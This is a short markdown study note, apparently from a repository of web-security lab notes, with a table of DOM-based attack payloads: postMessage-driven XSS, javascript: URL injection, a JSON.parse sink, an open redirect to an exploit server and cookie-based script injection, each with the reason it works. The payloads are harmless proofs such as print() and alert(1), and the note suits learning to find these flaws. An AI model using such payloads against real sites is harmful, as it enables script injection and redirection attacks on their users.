# DOM-based vulnerabilities

[< Back to all topics](../README.md)

## Payloads

| Lab | Context / sink | Payload | Why it works |
|-----|----------------|---------|--------------|
| DOM XSS using web messages | `addEventListener('message')` → `innerHTML` | Exploit iframe posts `<img src=1 onerror=print()>` via `postMessage` | No origin check on the message; data hits an HTML sink |
| Web messages and a JavaScript URL | message → `location.href` | `postMessage('javascript:print()//http:')` | Tainted message flows into a navigation sink |
| Web messages and JSON.parse | message `JSON.parse`d → sink | `{"type":"load-channel","url":"javascript:print()"}` | Parsed object's `url` goes to `location` |
| DOM-based open redirection | `location` built from param | `?url=https://exploit-server.net/` (or `#`) | User-controlled value used as redirect target |
| DOM-based cookie manipulation | value written to `document.cookie` then reflected | `?productId=...&'><script>alert(1)</script>` (becomes `lastViewedProduct` cookie) | Cookie set from URL is later written into the page unescaped |

## Notes

- Web-message labs: host an iframe/`postMessage` on the exploit server; most need no interaction.
- Always check for an origin check in the `message` handler; its absence is the bug.
